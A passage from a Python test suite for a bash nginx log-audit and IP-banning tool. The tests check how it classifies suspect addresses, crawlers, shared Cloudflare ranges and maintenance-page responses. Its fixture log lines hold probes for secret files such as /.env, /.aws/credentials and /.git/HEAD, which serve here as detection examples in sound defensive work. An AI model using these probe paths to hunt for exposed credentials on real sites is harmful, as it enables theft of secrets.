        rc, out, err = self.run_cmd(["bash", self.prog, "--unban-check", "--yes", "--no-prompt"], input_text="")
        self.assertIn("11.55.161.77", open(os.path.join(self.d, "rules")).read(), out + err)

    # --- --unban-check (1.34) ------------------------------------------------------------------------------------------
    def _bannissements(self):
        """Six bannissements de natures différentes, mêlés aux règles qui ne sont PAS des bannissements manuels."""
        self.mock("iptables", f'F={self.d}/rules; touch $F; o=$1; shift\ncase $o in\n'
                              f' -S) echo "-P INPUT ACCEPT"; echo "-A INPUT ! -s 127.0.0.1/32 -p tcp -m tcp --dport 10000 -j DROP"; '
                              f'echo "-A INPUT -m set --match-set crowdsec-blocklist-v4 src -j DROP"; echo "-A INPUT -j f2b-sshd"; '
                              f'sed -E "s#^INPUT -s ([^ ]+) -j DROP\\$#-A INPUT -s \\1/32 -j DROP#" $F;;\n'
                              f' -C) grep -qxF "$*" $F;; -I) echo "$*" >> $F;; -D) grep -qxF "$*" $F || exit 1; grep -vxF "$*" $F > $F.t; mv $F.t $F;;\nesac')
        with open(os.path.join(self.d, "rules"), "w") as f:
            f.writelines(f"INPUT -s {ip} -j DROP\n" for ip in ("11.68.110.86", "11.55.161.77", "11.159.48.202", "11.126.46.49", "198.51.100.99"))
        self.mock("host", 'case "$1" in 11.68.110.86) echo "x pointer 86.110.68.11.bc.googleusercontent.com.";; '
                          '11.55.161.77) echo "x pointer 77.161.55.11.bc.googleusercontent.com.";; *) exit 1;; esac')
        self.mock("nginx", '[[ "$1" == -T ]] && printf "allow 11.126.46.49;\\n"')
        self.add(acc("11.68.110.86", "27/Sep/2026", "03:04:47", "/events", 403, "python-requests/2.33.0"),
                 acc("11.68.110.86", "27/Sep/2026", "03:37:43", "/en_CA/events", 200, "Mozilla/5.0"),
                 acc("11.55.161.77", "25/Sep/2026", "12:22:01", "/config/.env", 404, "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)"),
                 acc("11.55.161.77", "25/Sep/2026", "12:22:02", "/src/.env", 404, "CCBot/2.0"),
                 acc("11.55.161.77", "25/Sep/2026", "12:22:03", "/app/.env", 404, "Mozilla/5.0 (compatible; GPTBot/1.1)"),
                 acc("11.126.46.49", "26/Sep/2026", "10:00:00", "/web", 200, "Mozilla/5.0 (Windows NT 10.0) Chrome/152"))
        with open(os.path.join(self.logs, "odoo-catchall-444.log"), "w") as f:
            f.write(catchall("11.159.48.202", "25/Sep/2026", "/.env"))

    @unittest.skipUnless(os.geteuid() == 0, "--unban-check exige root")
    def test_section3_liste_les_pages_200_et_les_refus_a_part(self):
        """2.148 : la section 3 (faux positif possible) liste les pages servies en 200 ET les refus, chacun sur sa ligne."""
        self._bannissements()
        ip = "198.51.100.80"
        with open(os.path.join(self.logs, "blocked-probes.log"), "a") as f:
            f.write(f'{ip} - - [26/Oct/2026:09:00:00 +0000] "GET /.env HTTP/1.1" 404 146 "-" "Ruby" host="www.exemple.org"\n')
        self.add(acc(ip, "26/Oct/2026", "09:00:01", "/accueil"), acc(ip, "26/Oct/2026", "09:00:02", "/accueil"))
        rc, out, err = self.run_cmd(["bash", self.prog, "prod", "--unban-check", "--no-prompt"])
        self.assertEqual(rc, 0, err)
        self.assertIn(f"{ip}, refusées : 1x /.env (404)", out)
        self.assertIn(f"{ip}, servies (200) : 2x /accueil", out)

    @unittest.skipUnless(os.geteuid() == 0, "--unban-check exige root")
    def test_section3_suspectes_et_faux_positifs(self):
        """2.192 (request of 2026-12-22): an address that asked for sensitive files is a SUSPECT even if it got pages 200; a refusal of an ordinary page
        stays a possible false positive; a Cloudflare address (WARP, iCloud relay) is shared; a sensitive file answered with 200 is a [FAIL]."""
        self.mock("iptables", 'case "$1" in -S) echo "-P INPUT ACCEPT";; -C) exit 1;; esac')
        cdn = os.path.join(os.path.dirname(self.prog), "nginx", "cdn")
        os.makedirs(cdn, exist_ok=True)
        with open(os.path.join(cdn, "cloudflare-ips.txt"), "w") as f:
            f.write("# test\n104.16.0.0/12\n")
        refus = lambda ip, u: f'{ip} - - [26/Oct/2026:09:00:00 +0000] "GET {u} HTTP/1.1" 404 146 "-" "x" host="www.exemple.org"\n'
        with open(os.path.join(self.logs, "blocked-probes.log"), "a") as f:
            f.writelines([refus("198.51.100.80", "/.env"), refus("198.51.100.80", "/.pypirc"), refus("104.28.219.137", "/.aws/credentials"),
                          refus("198.51.100.81", "/website/form/")] + [refus(f"198.51.100.{k}", "/.git/HEAD") for k in range(100, 112)])
        self.add(*(acc(ip, "26/Oct/2026", "09:00:01", "/accueil") for ip in
                   ["198.51.100.80", "104.28.219.137", "198.51.100.81"] + [f"198.51.100.{k}" for k in range(100, 112)]))
        def section(lang):
            _, out, err = self.run_cmd(["bash", self.prog, "prod", "--unban-check", "--no-prompt", "--lang", lang])
            out = re.sub(r"\x1b\[[0-9;]*m", "", out)
            self.assertIn("\n3) ", out, err)
            return out[out.index("\n3) "):out.index("\n4) ")]
        s3 = section("fr")
        self.assertIn("14 adresse(s) SUSPECTE(S)", s3)
        self.assertIn("198.51.100.80 SUSPECTE : 2 demande(s) de fichiers sensibles\n", s3)
        self.assertIn("104.28.219.137 SUSPECTE : 1 demande(s) de fichiers sensibles ; adresse PARTAGÉE", s3)
        self.assertEqual(s3.count(" SUSPECTE : "), 10)
        self.assertIn("1 autre(s) adresse(s) refusée(s) sans fichier sensible", s3)
        self.assertNotIn("198.51.100.81 SUSPECTE", s3)
        self.assertIn("198.51.100.81, refusées : 1x /website/form/ (404)", s3)
        self.assertIn("[OK] aucun fichier sensible", s3)
        self.add(acc("198.51.100.82", "26/Oct/2026", "09:00:01", "/.env?x=1"), acc("198.51.100.83", "26/Oct/2026", "09:00:01", "/web/login?redirect=/.env"))
        en = section("en")
        self.assertIn("[FAIL] sensitive file requested and answer 200", en)
        self.assertRegex(en, r"1x /\.env  198\.51\.100\.82\n")
        self.assertNotIn("198.51.100.83", en)
        self.assertIn("198.51.100.80 SUSPECT : 2 request(s) for sensitive files", en)

    @staticmethod
    def _panne(ip, sec, path, code, us="502", ua=CHROME):
        """A line of the real log format (combined_host) when Odoo does not answer."""
        return (f'{ip} - - [26/Oct/2026:09:01:{sec:02d} -0400] "GET {path} HTTP/1.1" {code} 1033 "-" "{ua}" host="www.exemple.org" rl=321 rt=0.001 '
                f'urt="0.000" us={us} rid=0a1b ct="-"\n')

    def test_odoo_arrete_n_est_pas_une_erreur_du_visiteur(self):
        """2.194: 25 reloads during a stop of Odoo (502, us=502) are not "25 errors"; the same 502 without us= of the maintenance still count, and
        a User-Agent cannot imitate the field."""
        faux = CHROME + ' urt=\\x220.000\\x22 us=502 '
        self.add(*(self._panne("11.70.0.1", k, "/", 502) for k in range(25)), *(self._panne("11.70.0.2", k, "/", 504, us="502, 504") for k in range(25)),
                 *(self._panne("11.70.0.3", k, "/", 404, us="404", ua=faux) for k in range(25)))
        for ip, attendu in (("11.70.0.1", "Taux d'erreurs : 0/25"), ("11.70.0.2", "Taux d'erreurs : 0/25"), ("11.70.0.3", "Taux d'erreurs élevé : 25/25")):
            _, out, _ = self.run_cmd(["bash", self.prog, "prod", "--investigate", ip, "--no-prompt", "--lang", "fr"])
            self.assertIn(attendu, out, ip)

    @unittest.skipUnless(os.geteuid() == 0, "--unban-check exige root")
    def test_page_de_maintenance_n_est_pas_un_fichier_servi(self):
        """2.194 (34.39.251.237, Odoo DEV, 2026-12-03): /credentials.json answered 200 with us=502 is the maintenance page, not a leak."""
        self.mock("iptables", 'case "$1" in -S) echo "-P INPUT ACCEPT";; -C) exit 1;; esac')
        with open(os.path.join(self.logs, "blocked-probes.log"), "a") as f:
            f.write('198.51.100.95 - - [26/Oct/2026:09:01:00 -0400] "GET /.env HTTP/1.1" 404 146 "-" "x" host="www.exemple.org"\n')
        self.add(self._panne("198.51.100.95", 1, "/credentials.json", 200))
        _, out, err = self.run_cmd(["bash", self.prog, "prod", "--unban-check", "--no-prompt", "--lang", "fr"])
        self.assertIn("[OK] aucun fichier sensible", out, err)
        self.assertNotIn("198.51.100.95", out)
        self.add(self._panne("198.51.100.95", 2, "/credentials.json", 200, us="200"))
        _, out, _ = self.run_cmd(["bash", self.prog, "prod", "--unban-check", "--no-prompt", "--lang", "fr"])
        self.assertIn("1x /credentials.json  198.51.100.95", out)

    def _suspectes(self):
        """An attacker (30 sensitive files, pages 200), a small suspect, a banned one and a Cloudflare address, all in section 3."""
        self.mock("iptables", f'F={self.d}/rules; touch $F; case "$1" in -S) echo "-P INPUT ACCEPT"; sed "s/^/-A /" $F;; '
                              '-C) [[ "$4" == 198.51.100.92 ]] || { shift; grep -qxF -- "$*" $F; };; -I) shift; echo "$*" >> $F;; esac')
        cdn = os.path.join(os.path.dirname(self.prog), "nginx", "cdn")
        os.makedirs(cdn, exist_ok=True)
        with open(os.path.join(cdn, "cloudflare-ips.txt"), "w") as f:
            f.write("104.16.0.0/12\n")
        self.attaquant = "11.83.10.20"                                      # hosting provider (reverse name of the mock "host")
        vues = {self.attaquant: 30, "198.51.100.91": 1, "198.51.100.92": 2, "104.28.219.137": 2}
        with open(os.path.join(self.logs, "blocked-probes.log"), "a") as f:
            for ip, n in vues.items():
                f.writelines(f'{ip} - - [26/Oct/2026:09:00:0{k % 10} +0000] "GET /.env.{k} HTTP/1.1" 404 146 "-" "curl/8.5.0" host="www.exemple.org"\n' for k in range(n))
        self.add(*(acc(ip, "26/Oct/2026", "09:00:01", "/accueil", 200, "curl/8.5.0") for ip in vues))

    @unittest.skipUnless(os.geteuid() == 0, "--unban-check exige root")
    def test_suspectes_sans_terminal_commande_seulement(self):
        """2.193: without a terminal, no investigation: the command with every suspect, without the banned nor the shared address."""
        self._suspectes()
        _, out, err = self.run_cmd(["bash", self.prog, "prod", "--unban-check", "--no-prompt", "--lang", "fr"])
        self.assertIn("2 adresse(s) à enquêter ; laissées de côté : 1 déjà bannie(s), 1 partagée(s) (Cloudflare)", out, err)
        self.assertIn(f"Commande : nginx-log-audit.sh prod --investigate {self.attaquant} 198.51.100.91\n", out)

    @unittest.skipUnless(os.geteuid() == 0, "--unban-check exige root")
    def test_suspectes_enquetees_puis_bannies_sur_demande(self):
        """2.193 (request of 2026-12-22): one question investigates every suspect of section 3, a second one bans those with the verdict BANNIR."""
        self._suspectes()
        texte, envoyees = self.run_pty(["bash", self.prog, "prod", "--unban-check", "--lang", "fr"],
                                       [(b"sur ces 2 adresse(s) ? [o/N]", b"o\n", 0.3), (f"Bannir {self.attaquant} maintenant ? [o/N]".encode(), b"o\n", 0.3)])
        self.assertEqual(envoyees, 2, texte)
        self.assertRegex(texte, re.escape(self.attaquant) + r"\s+BANNIR\s+[3-7]/7")
        self.assertNotRegex(texte, r"198\.51\.100\.91\s+BANNIR")
        self.assertIn("Bannies : 1 ; laissées : 0 ; échecs : 0", texte)
        with open(os.path.join(self.d, "rules")) as f:
            regles = f.read()
        self.assertIn(self.attaquant, regles)
        self.assertNotIn("198.51.100.91", regles)
        _, journal, _ = self.run_cmd(["bash", self.prog, "--ban-history", "--lang", "fr"])
        self.assertIn("(--unban-check, section 3) : score", journal)

    @unittest.skipUnless(os.geteuid() == 0, "--unban-check exige root")
    def test_unban_check_and_the_hourly_report_never_wait_for_each_other(self):
        """2.205: 15 hourly reports were abandoned on 2026-12-23 while --unban-check waited for an answer. With the general lock held by a report all
        along, --unban-check asks, and the ban is applied; two --unban-check never run together."""
        locks = os.path.join(self.d, "locks")
        os.makedirs(locks)
        env = {"NGINX_TOOLS_LOCK_DIR": locks, "NGINX_TOOLS_LOCK_WAIT": "1"}
        self._suspectes()
        with open(os.path.join(locks, "nginx-log-audit.lock"), "w") as general:
            fcntl.flock(general, fcntl.LOCK_EX)
            text, sent = self.run_pty(["bash", self.prog, "prod", "--unban-check", "--lang", "fr"],
                                      [(b"sur ces 2 adresse(s) ? [o/N]", b"o\n", 0.3), (f"Bannir {self.attaquant} maintenant ? [o/N]".encode(), b"o\n", 0.3)], env)
            self.assertEqual(sent, 2, text)
            self.assertIn("Bannies : 1 ; laissées : 0 ; échecs : 0", text)
            rc, _, err = self.run_cmd(["bash", self.prog, "prod"], env)
            self.assertEqual(rc, 75, err)                                      # two reports still never run together
        with open(os.path.join(locks, "nginx-log-audit-unban.lock"), "w") as own:
            fcntl.flock(own, fcntl.LOCK_EX)
            for option in ("--unban-check", "--unban-recommended"):
                rc, _, err = self.run_cmd(["bash", self.prog, "prod", option, "--no-prompt"], env)
                self.assertEqual(rc, 75, err)
            rc, _, err = self.run_cmd(["bash", self.prog, "prod"], env)        # the hourly report runs meanwhile
            self.assertEqual(rc, 0, err)

    def _proprietaires(self, plages):
        """RDAP answers: {start of the address: organisation}."""
        cas = " ".join(f"*rdap.org/ip/{debut}*) echo '" + json.dumps({"name": nom.upper().replace(" ", "-")[:12], "country": "US", "entities": [
            {"roles": ["registrant"], "vcardArray": ["vcard", [["fn", {}, "text", nom]]]}]}) + "'; exit 0;;" for debut, nom in plages.items())
        self.mock("curl", f'for a in "$@"; do case "$a" in {cas} esac; done; exit 1')

    @unittest.skipUnless(os.geteuid() == 0, "--unban-check exige root")
    def test_suspectes_groupees_par_proprietaire(self):
        """2.198 (request of 2026-12-23, 108 questions): one question per owner: "all", "one by one", or none (Enter)."""
        self._suspectes()
        nuage, loue, autre = ["11.85.1.1", "11.85.1.2"], ["11.86.1.1", "11.86.1.2"], ["11.87.1.1", "11.87.1.2"]
        self._proprietaires({"11.85.": "Nuage Un", "11.86.": "Hote Deux", "11.87.": "Reseau Trois"})
        with open(os.path.join(self.logs, "blocked-probes.log"), "a") as f:
            for rang, ip in enumerate(nuage + loue + autre):
                f.writelines(f'{ip} - - [26/Oct/2026:09:00:0{k % 10} +0000] "GET /.env.{k} HTTP/1.1" 404 146 "-" "curl/8.5.0" host="www.exemple.org"\n'
                             for k in range(29 - rang))
        self.add(*(acc(ip, "26/Oct/2026", "09:00:01", "/accueil", 200, "curl/8.5.0") for ip in nuage + loue + autre))
        groupe = "Bannir ces 2 adresses ? [o = toutes / N = aucune / d = une par une]".encode()
        texte, envoyees = self.run_pty(["bash", self.prog, "prod", "--unban-check", "--lang", "fr"],
                                       [(b"sur ces 8 adresse(s) ? [o/N]", b"o\n", 0.3), (groupe, b"o\n", 0.3), (groupe, b"d\n", 0.3),
                                        (b"Bannir 11.86.1.1 (", b"n\n", 0.5), (b"Bannir 11.86.1.2 (", b"o\n", 0.5), (groupe, b"\n", 0.3),
                                        (f"Bannir {self.attaquant} maintenant ? [o/N]".encode(), b"n\n", 0.3)], timeout=180)
        self.assertEqual(envoyees, 7, texte)
        self.assertIn("1/4  Nuage Un : 2 adresse(s)", re.sub(r"\x1b\[[0-9;]*m", "", texte))
        self.assertIn("Bannies : 3 ; laissées : 4 ; échecs : 0", texte)
        with open(os.path.join(self.d, "rules")) as f:
            regles = f.read()
        self.assertEqual([ip for ip in nuage + loue + autre + [self.attaquant] if ip in regles], nuage + loue[1:])

    META = "meta-externalagent/1.1 (+https://developers.facebook.com/docs/sharing/webmasters/crawler)"

    def _enq(self, ip):
        _, out, err = self.run_cmd(["bash", self.prog, "prod", "--investigate", ip, "--no-prompt", "--lang", "fr"])
        return re.sub(r"\x1b\[[0-9;]*m", "", out + err)

    def _robot_meta(self, ip, refusees, ua=META):
        self.add(*(acc(ip, "20/Dec/2026", f"10:{k // 60:02d}:{k % 60:02d}", f"/blog/presentations-3/tag/t{k}-7,x{k}-40", 200, ua) for k in range(80)))
        with open(os.path.join(self.logs, "blocked-probes.log"), "a") as f:
            f.writelines(f'{ip} - - [20/Dec/2026:11:00:{k:02d} -0400] "GET {u} HTTP/1.1" 404 146 "-" "{ua}" host="www.exemple.org"\n' for k, u in enumerate(refusees))

    def test_robot_de_meta_verifie_jamais_banni(self):
        """2.198 (57.141.0.x, 2026-12-23): Meta names itself, its address is its own: no ban for the filters, the sweep and a few refused pages."""
        self._proprietaires({"57.141.": "Meta Platforms Ireland Limited", "11.57.": "Quelque Hebergeur"})
        refus = [f"/page{k}.php" for k in range(12)]
        self._robot_meta("57.141.0.10", refus)
        out = self._enq("57.141.0.10")
        self.assertIn("Verdict : NE PAS BANNIR", out)
        self.assertIn("robot de Meta vérifié : il se nomme meta-externalagent et l'adresse appartient à Meta Platforms", out)
        self.assertNotIn("bannissement recommandé", out)
        self.mock("iptables", 'case "$1" in -S) echo "-P INPUT ACCEPT"; echo "-A INPUT -s 57.141.0.10/32 -j DROP";; -C) [[ "$4" == 57.141.0.10 ]];; esac')
        self.assertIn("Verdict : LEVER LE BANNISSEMENT", self._enq("57.141.0.10"))      # already banned by mistake: the lift is proposed
        self._robot_meta("11.57.0.10", refus)                                  # the name alone: an impostor
        out = self._enq("11.57.0.10")
        self.assertIn("Verdict : BANNIR", out)
        self._robot_meta("57.141.0.11", refus + ["/.env", "/.git/HEAD", "/.aws/credentials"])     # a clear attack
        out = self._enq("57.141.0.11")
        self.assertIn("Verdict : BANNIR", out)

    def test_plan_du_site_aspx_n_est_pas_un_fichier_sensible(self):
        """2.198: /SiteMap.aspx is a robot looking for the site map; /admin.aspx stays a sensitive file."""
        ip = "11.58.0.10"
        self.add(*(acc(ip, "20/Dec/2026", f"10:0{k}:00", u, 404) for k, u in enumerate(["/SiteMap.aspx", "/SiteMap.aspx", "/sitemap.php", "/SiteMap.aspx?x=1"])))
        self.assertIn("Recherche de fichiers sensibles : 0 requêtes", self._enq(ip))
        self.add(*(acc("11.58.0.11", "20/Dec/2026", f"10:0{k}:00", u, 404) for k, u in enumerate(["/admin.aspx", "/x/SiteMap.aspx", "/login.aspx"])))
        self.assertRegex(self._enq("11.58.0.11"), r"Recherche de fichiers sensibles : 3 requêtes")

    @unittest.skipUnless(os.geteuid() == 0, "--unban-check exige root")
    def test_suspectes_bannies_une_par_une(self):
        """2.195 (request of 2026-12-23, 29 addresses in one question): one question per address; "no" leaves the address, Ctrl-C stops the questions."""
        self._suspectes()
        ips = [self.attaquant, "11.83.10.21", "11.83.10.22", "11.83.10.23"]
        with open(os.path.join(self.logs, "blocked-probes.log"), "a") as f:
            for rang, ip in enumerate(ips[1:]):                              # fewer requests each: the order of the questions is known
                f.writelines(f'{ip} - - [26/Oct/2026:09:00:0{k % 10} +0000] "GET /.env.{k} HTTP/1.1" 404 146 "-" "curl/8.5.0" host="www.exemple.org"\n'
                             for k in range(28 - rang))
        self.add(*(acc(ip, "26/Oct/2026", "09:00:01", "/accueil", 200, "curl/8.5.0") for ip in ips[1:]))
        question = lambda ip: f"Bannir {ip} maintenant ? [o/N]".encode()
        texte, envoyees = self.run_pty(["bash", self.prog, "prod", "--unban-check", "--lang", "fr"],
                                       [(b"sur ces 5 adresse(s) ? [o/N]", b"o\n", 0.3), (question(ips[0]), b"n\n", 0.3), (question(ips[1]), b"o\n", 0.3),
                                        (question(ips[2]), b"\x03", 0.3)], timeout=120)
        self.assertEqual(envoyees, 4, texte)
        self.assertIn("Arrêt demandé", texte)
        self.assertNotIn(question(ips[3]).decode(), texte)
        self.assertIn("Bannies : 1 ; laissées : 3 ; échecs : 0", texte)
        with open(os.path.join(self.d, "rules")) as f:
            regles = f.read()
        self.assertEqual([ip for ip in ips if ip in regles], [ips[1]])

    @unittest.skipUnless(os.geteuid() == 0, "--unban-check exige root")
    def test_suspectes_reponse_non_ne_change_rien(self):
        self._suspectes()
        texte, _ = self.run_pty(["bash", self.prog, "prod", "--unban-check", "--lang", "fr"], [(b"sur ces 2 adresse(s) ? [o/N]", b"n\n", 0.3)])
        self.assertIn("Aucune enquête. Plus tard : nginx-log-audit.sh prod --investigate", texte)
        self.assertNotRegex(texte, r"Bannir \S+ maintenant")

    @unittest.skipUnless(os.geteuid() == 0, "--unban-check exige root")
    def test_unban_check_verdicts(self):
        self._bannissements()
        rc, out, err = self.run_cmd(["bash", self.prog, "prod", "--unban-check", "--no-prompt"])
        self.assertEqual(rc, 0, err)
        self.assertIn("5 bannissements manuels", out)                 # port rules, ipset, fail2ban excluded
        bloc = lambda ip: out[out.index(f"] {ip} —"):].split("\n--- [")[0]
        # 2.85: every verdict is the one of --investigate (verdict_par_enquete), displayed under the address
        self.assertIn("Verdict : LEVER LE BANNISSEMENT", bloc("11.68.110.86"))
        self.assertIn("Levée RECOMMANDÉE : aucun signe d'hostilité", bloc("11.68.110.86"))
        self.assertIn("(score ", bloc("11.68.110.86"))
        self.assertIn("Bannissement JUSTIFIÉ (verdict : GARDER LE BANNISSEMENT)", bloc("11.55.161.77"))
        self.assertIn("Bannissement JUSTIFIÉ", bloc("11.159.48.202"))             # catch-all seulement
        self.assertIn("capteur catch-all", bloc("11.159.48.202"))
        self.assertIn("adresse protégée", bloc("11.126.46.49"))
        self.assertIn("aucune trace dans les journaux conservés", bloc("198.51.100.99"))
        self.assertNotRegex(out, r"banni le \S+ \S+\S+ \S+", "date doublée")
        self.assertRegex(out, r"\n\s+2\s+justifiés\n\s+3\s+levées recommandées\n")      # BILAN: one aligned line per counter since 2.121

    @unittest.skipUnless(os.geteuid() == 0, "--unban-check exige root")
    def test_unban_check_refus_repetes_justifient_le_bannissement(self):
        """2.45 : une IP sans aucune requête au site ni au capteur catch-all, mais refusée à répétition (blocked-probes.log),
        est justifiée (ce sont des refus certains), au lieu d'être « sans trace »."""
        self._bannissements()
        with open(os.path.join(self.d, "rules"), "a") as f:
            f.write("INPUT -s 198.51.100.98 -j DROP\n")
        with open(os.path.join(self.logs, "blocked-probes.log"), "w") as f:
            f.writelines(acc("198.51.100.98", "26/Oct/2026", f"09:00:{i:02d}", "/.git/config", 404, "curl/8.5.0") for i in range(3))
        rc, out, err = self.run_cmd(["bash", self.prog, "prod", "--unban-check", "--no-prompt"])
        self.assertEqual(rc, 0, err)
        bloc = out[out.index("] 198.51.100.98 "):].split("\n--- [")[0]
        self.assertIn("tentatives d'accès à des fichiers sensibles", bloc)       # 2.85: the refusals of blocked-probes.log are read by --investigate
        self.assertIn("Bannissement JUSTIFIÉ", bloc)
        self.assertNotIn("Réévaluation impossible", bloc)

    LINKEDIN = "LinkedInBot/1.0 (compatible; Mozilla/5.0; Apache-HttpClient +http://www.linkedin.com)"

    def _score_of(self, ip):
        _, out, _ = self.run_cmd(["bash", self.prog, "prod", "--investigate", ip, "--no-prompt"])
        found = re.search(r"Score (?:d'indices )?:? ?(\d)/7", out)
        self.assertIsNotNone(found, out)
        return int(found.group(1)), out

    def test_2173_link_erased_letter_by_letter_is_never_a_sign(self):
        """2.173: a person erases the end of a link in a LinkedIn message: the preview robot asks every shorter URL (404, several per second)."""
        link = "/event/diner-linux-a-vaudreuil-19-decembre-2026-124/register"
        self.add(acc("198.51.100.81", "18/Dec/2026", "18:15:40", link, 200, self.LINKEDIN),
                 *(acc("198.51.100.81", "18/Dec/2026", f"18:15:{40 + n // 5:02d}", link[:-n], 404, self.LINKEDIN) for n in range(1, 41)))
        score, out = self._score_of("198.51.100.81")
        self.assertEqual(score, 0, out)
        self.assertIn("Aperçu de lien : 40 ", out)

    def test_2173_a_real_sweep_still_counts(self):
        self.add(*(acc("198.51.100.82", "18/Dec/2026", f"18:15:{40 + n // 5:02d}", f"/{n * 7919 % 10007}/page", 404) for n in range(1, 41)))
        score, out = self._score_of("198.51.100.82")
        self.assertGreaterEqual(score, 2, out)
        self.assertNotIn("Aperçu de lien", out)
        self.add(*(acc("198.51.100.84", "18/Dec/2026", "18:15:40", f"/page-{n}", 404) for n in sorted(range(40), key=str)))      # /page-1, /page-10, /page-11: an enumeration
        score, out = self._score_of("198.51.100.84")
        self.assertGreaterEqual(score, 2, out)
        self.assertNotIn("Aperçu de lien", out)
        # secret files asked letter by letter are not a preview
        self.add(*(acc("198.51.100.83", "18/Dec/2026", "18:16:00", "/.env.backup"[:n], 404) for n in range(5, 13)))
        score, out = self._score_of("198.51.100.83")
        self.assertNotIn("Aperçu de lien : 8", out)
        self.assertGreaterEqual(score, 1, out)

    @unittest.skipUnless(os.geteuid() == 0, "--unban-check exige root")
    def test_unban_check_une_seule_rafale_suit_le_verdict_de_investigate(self):
        """2.85 : une seule rafale de pages, sans signe fort : --unban-check donne le verdict de --investigate (LEVER LE BANNISSEMENT),
        plus un verdict « à vérifier » propre à --unban-check ; plus rien à revoir à la main."""
        self._bannissements()
        with open(os.path.join(self.d, "rules"), "a") as f:
            f.write("INPUT -s 198.51.100.97 -j DROP\n")
        self.add(*(acc("198.51.100.97", "26/Oct/2026", "10:00:00", f"/shop/produit-{i}", 200, CHROME) for i in range(16)))
        rc, out, err = self.run_cmd(["bash", self.prog, "prod", "--unban-check", "--no-prompt"])
        self.assertEqual(rc, 0, err)
        bloc = out[out.index("] 198.51.100.97 "):].split("\n--- [")[0]
        self.assertIn("Verdict : LEVER LE BANNISSEMENT", bloc)
        self.assertIn("une seule rafale de pages, sans signe fort", bloc)
        self.assertNotIn("Bannissement JUSTIFIÉ", bloc)
        self.assertRegex(out, r"\n\s+0\s+à vérifier\n")      # BILAN: one aligned line per counter since 2.121
        revue = out[out.index("AUTRES POINTS À RE-VÉRIFIER"):]
        self.assertIn("1) Adresses de l'équipe", revue)
        self.assertIn("5) Bannissements à vérifier à la main", revue)
        self.assertIn("aucun bannissement à revoir", revue)
        # the verdict shown by --unban-check is the one of --investigate, word for word
        _, inv, _ = self.run_cmd(["bash", self.prog, "prod", "--investigate", "198.51.100.97", "--no-prompt"])
        self.assertIn("Verdict : LEVER LE BANNISSEMENT", inv)

    @unittest.skipUnless(os.geteuid() == 0, "--unban-check exige root")
    def test_unban_check_leve_meme_si_le_fichier_n_est_pas_executable(self):
        """1.34 : la relance directe exigeait le droit d'exécution — lancé par « bash », la levée échouait en silence
        (« Permission denied » filtré) et arrêtait le script. Relance désormais par « bash »."""
        self._bannissements()
        os.chmod(self.prog, 0o644)
        # 2.51: addresses are in numeric order (11.68 before 11.126), so the answers follow that order.
        text, sent = self.run_pty(["bash", self.prog, "prod", "--unban-check"],
                                  [(b"Lever le bannissement de 11.68.110.86", b"n\n", 0.3),
                                   (b"Lever le bannissement de 11.126.46.49", b"o\n", 0.3),
                                   (b"Lever le bannissement de 198.51.100.99", b"n\n", 0.3)])      # 2.85: no trace = lift recommended by --investigate
        self.assertIn("Règle iptables retirée pour 11.126.46.49", text)
        self.assertIn("Bannissement conservé", text)
        self.assertIn("dont 1 effectuée", text)
        regles = open(os.path.join(self.d, "rules")).read()
        self.assertNotIn("11.126.46.49", regles)
        self.assertIn("11.68.110.86", regles)
        self.assertIn("leve\t11.126.46.49", open(os.path.join(self.env["NGINX_LOG_AUDIT_STATE_DIR"], "bans.tsv")).read())

    # --- interactif (vrai terminal, root requis pour la question) -------------------------------------------------------
    def _burst_aws(self):
        """2.93 : une rafale seule ne suffit plus à proposer le bannissement ; il faut un signe d'hostilité
        (ici trois sondes de fichiers sensibles), sinon la question « maintenant ? [o/N] » n'est pas posée."""
        self.add(*(acc("11.22.62.38", "25/Sep/2026", f"19:28:5{i % 10}", f"/page{i}") for i in range(10)))
        self.add(acc("11.22.62.38", "25/Sep/2026", "19:30:00", "/x", 200, "python-httpx/0.28.1"))
        self.add(*(acc("11.22.62.38", "25/Sep/2026", f"19:31:0{i}", "/.env", 404) for i in range(3)))

    @unittest.skipUnless(os.geteuid() == 0, "la question de bannissement exige root")
    def test_ctrl_c_a_la_question_vaut_non_et_rapport_continue(self):
        """1.26 : Ctrl-C arrêtait tout le rapport (et bash 5.2 reprend un « read » après un piège INT)."""
        self._burst_aws()
        text, sent = self.run_pty(["bash", self.prog, "prod", "--history-active"], [(b"maintenant ? [o/N]", b"\x03", 0.3)])
        self.assertEqual(sent, 1)
        self.assertIn("Ctrl-C : non banni, le rapport continue", text)
        self.assertIn("RÉSUMÉ", text)
        self.assertFalse(os.path.exists(os.path.join(self.d, "rules")) and "11.22.62.38" in open(os.path.join(self.d, "rules")).read())

    @unittest.skipUnless(os.geteuid() == 0, "la question de bannissement exige root")
    def test_reponse_corrigee_avec_effacement_h_et_del(self):
        """1.32 : la touche d'effacement affichait « ^H » sans effacer (clients SSH qui envoient ^H) — readline."""
        for effacement in (b"\x08", b"\x7f"):
            with self.subTest(touche=effacement):
                if os.path.exists(os.path.join(self.d, "rules")):
                    os.remove(os.path.join(self.d, "rules"))
                for f in os.listdir(self.env["NGINX_LOG_AUDIT_STATE_DIR"]) if os.path.isdir(self.env["NGINX_LOG_AUDIT_STATE_DIR"]) else []:
                    os.remove(os.path.join(self.env["NGINX_LOG_AUDIT_STATE_DIR"], f))
                with open(self.access, "w"):
                    pass
                self._burst_aws()
                text, _ = self.run_pty(["bash", self.prog, "prod", "--history-active"],
                                       [(b"maintenant ? [o/N]", b"n" + effacement + b"o\n", 0.2), (b"en jours (Entr", b"\n", 0.3), (b"Justification (enregistr", b"\n", 0.3)])
                self.assertIn("Règle iptables ajoutée", text, "réponse « n », effacée, puis « o » : doit bannir")

    @unittest.skipUnless(os.geteuid() == 0, "la question de bannissement exige root")
    def test_reponse_tapee_lentement_acceptee(self):
        """1.26 : « $? » après un « if » sans « else » valait 0 — une réponse tapée en plus d'1 s était ignorée."""
        self._burst_aws()
        text, _ = self.run_pty(["bash", self.prog, "prod", "--history-active"], [(b"maintenant ? [o/N]", b"o\n", 1.5), (b"en jours (Entr", b"\n", 0.3), (b"Justification (enregistr", b"\n", 0.3)])
        self.assertIn("Règle iptables ajoutée", text)
        self.assertIn("11.22.62.38", open(os.path.join(self.d, "rules")).read())


    def refus(self, ip, jour, url, code=404, n=1):
        """Lignes du journal des REFUS de nginx (blocked-probes.log, format combined_host)."""
        return "".join(f'{ip} - - [{jour}:10:00:0{i} +0000] "GET {url} HTTP/1.1" {code} 146 "-" "zgrab/0.x" host="www.exemple.org"\n' for i in range(n))

    def test_preuves_de_bannissement_incluent_les_requetes_refusees(self):
